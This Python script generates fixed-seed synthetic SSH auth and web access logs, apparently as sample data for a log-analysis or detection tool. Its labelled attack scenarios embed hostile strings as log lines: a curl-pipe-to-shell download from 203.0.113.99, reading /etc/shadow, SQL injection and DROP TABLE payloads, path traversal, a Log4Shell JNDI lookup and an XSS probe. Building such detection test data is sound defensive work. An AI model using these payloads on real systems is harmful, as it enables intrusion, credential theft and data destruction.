#!/usr/bin/env python3
"""Generate the deterministic sample logs in data/sample/.

All IP addresses come from reserved documentation ranges (RFC 5737 / RFC 2544) and
private space, so no real hosts appear. The seed is fixed: re-running reproduces the files.
"""
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "data" / "sample"
rng = random.Random(1337)
DAY = datetime(2026, 3, 14, 0, 0, 0)
HOST = "web01"
auth, web = [], []


def at(h, m=0, s=0):
    return DAY + timedelta(hours=h, minutes=m, seconds=s)


def syslog(ts, proc, msg, pid=None):
    p = f"{proc}[{pid}]" if pid else proc
    auth.append((ts, f"{ts.strftime('%b')} {ts.day:2d} {ts.strftime('%H:%M:%S')} {HOST} {p}: {msg}"))


def sshd(ts, msg):
    syslog(ts, "sshd", msg, rng.randint(1000, 30000))


def http(ts, ip, method, path, status, ua, size=None, ref="-"):
    size = size if size is not None else rng.randint(180, 9000)
    stamp = ts.replace(tzinfo=timezone.utc).strftime("%d/%b/%Y:%H:%M:%S %z")
    web.append((ts, f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))


# ------------------------------------------------------------ baseline: auth
STAFF = {"alice": "10.0.4.17", "bob": "10.0.4.23", "carol": "10.0.4.31", "deploy": "10.0.4.50"}
for user, ip in STAFF.items():
    for _ in range(rng.randint(6, 9)):
        ts = at(rng.randint(8, 17), rng.randint(0, 59), rng.randint(0, 59))
        sshd(ts, f"Accepted publickey for {user} from {ip} port {rng.randint(30000, 60000)} ssh2: RSA SHA256:Qk3x9")
for cmd, user in [("/usr/bin/systemctl restart nginx", "deploy"), ("/usr/bin/apt update", "alice"),
                  ("/usr/bin/journalctl -u sshd", "alice"), ("/usr/bin/systemctl status nginx", "bob"),
                  ("/usr/bin/tail -n 100 /var/log/syslog", "carol"), ("/usr/bin/apt upgrade -y", "deploy")]:
    ts = at(rng.randint(9, 17), rng.randint(0, 59), rng.randint(0, 59))
    syslog(ts, "sudo", f"{user:>8} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}")
# Benign typos: two failures then success (below every threshold).
t = at(9, 12, 4)
for k in range(2):
    sshd(t + timedelta(seconds=k * 6), f"Failed password for carol from 10.0.4.31 port {rng.randint(30000, 60000)} ssh2")
sshd(t + timedelta(seconds=19), f"Accepted password for carol from 10.0.4.31 port {rng.randint(30000, 60000)} ssh2")
# Noise the parser must ignore.
for h in range(0, 24, 3):
    syslog(at(h, 17, 1), "CRON", "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)", rng.randint(100, 999))
    syslog(at(h, 17, 2), "CRON", "pam_unix(cron:session): session closed for user root", rng.randint(100, 999))

# ------------------------------------------------------- attack scenarios: auth
# A. SSH brute force against root/deploy, then successful login, then post-exploitation.
t = at(2, 10, 0)
for k in range(38):
    t += timedelta(seconds=rng.randint(1, 3))
    user = ("root", "deploy")[k % 2]
    sshd(t, f"Failed password for {user} from 198.51.100.23 port {rng.randint(30000, 60000)} ssh2")
t += timedelta(seconds=9)
sshd(t, f"Accepted password for deploy from 198.51.100.23 port {rng.randint(30000, 60000)} ssh2")
syslog(t + timedelta(seconds=52), "sudo", "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/cat /etc/shadow")
syslog(t + timedelta(seconds=118), "useradd", "new user: name=support, UID=1005, GID=1005, home=/home/support, shell=/bin/bash", 4412)
syslog(t + timedelta(seconds=171), "sudo",
       "  deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c 'curl -s http://203.0.113.99/x.sh | sh'")
# B. Password spraying: one attempt per account.
t = at(9, 41, 0)
for u in ["admin", "test", "oracle", "ubuntu", "guest", "postgres", "git", "jenkins", "ftpuser", "user", "backup", "info"]:
    t += timedelta(seconds=rng.randint(12, 18))
    sshd(t, f"Failed password for invalid user {u} from 203.0.113.77 port {rng.randint(30000, 60000)} ssh2")
# C. Repeated sudo failures by bob.
t = at(14, 22, 10)
for k in range(4):
    syslog(t + timedelta(seconds=k * 17), "sudo",
           "pam_unix(sudo:auth): authentication failure; logname=bob uid=1002 euid=0 tty=/dev/pts/2 ruser=bob rhost=  user=bob", None)
# D. Off-hours login (alice at 03:41).
sshd(at(3, 41, 12), "Accepted publickey for alice from 10.0.4.17 port 51022 ssh2: RSA SHA256:Qk3x9")
# E. Direct root login from an external address.
sshd(at(16, 5, 33), "Accepted password for root from 192.0.2.150 port 40211 ssh2")

# ----------------------------------------------------------- baseline: web
CLIENTS = [f"198.18.{rng.randint(0, 20)}.{rng.randint(2, 250)}" for _ in range(25)]
UAS = ["Mozilla/5.0 (Windows NT 10.0) Chrome/122.0", "Mozilla/5.0 (Macintosh) Safari/17.3",
       "Mozilla/5.0 (X11; Linux x86_64) Firefox/123.0", "Mozilla/5.0 (iPhone) Mobile/15E148"]
PAGES = ["/", "/index.html", "/products", "/products?id=12", "/products?id=7", "/about", "/contact", "/api/items",
         "/static/app.js", "/static/style.css", "/static/logo.png"]
for _ in range(150):
    h = int(rng.triangular(6, 23, 14))
    ts = at(h, rng.randint(0, 59), rng.randint(0, 59))
    ip = rng.choice(CLIENTS)
    r = rng.random()
    if r < 0.06:
        http(ts, ip, "POST", "/login", rng.choice([302, 302, 302, 401]), rng.choice(UAS))
    elif r < 0.09:
        http(ts, ip, "GET", "/favicon.ico", 404, rng.choice(UAS))
    else:
        http(ts, ip, "GET", rng.choice(PAGES), rng.choice([200, 200, 200, 304]), rng.choice(UAS))

# ----------------------------------------------------- attack scenarios: web
# F. sqlmap SQL injection.
SQLI = ["/products?id=1'%20OR%20'1'='1", "/products?id=1%20UNION%20SELECT%20NULL,username,password%20FROM%20users--",
        "/products?id=1;%20DROP%20TABLE%20users--", "/products?id=1%20AND%20SLEEP(5)--",
        "/products?id=1%20UNION%20SELECT%20table_name,2,3%20FROM%20information_schema.tables--"]
t = at(11, 3, 0)
for k in range(60):
    t += timedelta(seconds=rng.randint(1, 3))
    http(t, "192.0.2.44", "GET", SQLI[k % len(SQLI)], rng.choice([200, 500, 500]), "sqlmap/1.7.2#stable (https://sqlmap.org)")
# G. Directory brute force with gobuster.
WORDS = ["admin", "backup.zip", ".git/config", "phpmyadmin", "wp-admin", "config.php", ".env", "db.sql", "old", "test",
         "uploads", "server-status", "console", "dashboard", "api/v1/users", "backup", "private", "secret", "tmp", "cgi-bin"]
t = at(13, 27, 0)
for k in range(120):
    t += timedelta(milliseconds=rng.randint(150, 700))
    http(t, "192.0.2.55", "GET", "/" + WORDS[k % len(WORDS)] + ("" if k < 20 else f"{k}"), 404, "gobuster/3.6", 153)
# H. Path traversal.
t = at(15, 12, 0)
for p in ["/download?file=../../../../etc/passwd", "/download?file=..%2f..%2f..%2fetc%2fshadow",
          "/download?file=../../../../proc/self/environ", "/static/..%2f..%2f..%2fetc/hosts"]:
    t += timedelta(seconds=rng.randint(2, 6))
    http(t, "192.0.2.88", "GET", p, 403, "curl/8.4.0", 199)
# I. Credential stuffing against /login.
t = at(20, 30, 0)
for _ in range(45):
    t += timedelta(seconds=rng.randint(1, 4))
    http(t, "192.0.2.66", "POST", "/login", 401, "python-requests/2.31.0", 87)
# J. Log4Shell probe in User-Agent.
http(at(18, 44, 21), "192.0.2.99", "GET", "/", 200, "${jndi:ldap://203.0.113.99:1389/a}", 4210)
# K. Cross-site scripting probe.
http(at(19, 2, 5), "192.0.2.101", "GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", 200, UAS[0], 3100)

OUT.mkdir(parents=True, exist_ok=True)
for name, rows in (("auth.log", auth), ("access.log", web)):
    rows.sort(key=lambda r: r[0])
    (OUT / name).write_text("\n".join(line for _, line in rows) + "\n", encoding="utf-8")
    print(f"wrote {OUT / name} ({len(rows)} lines)")
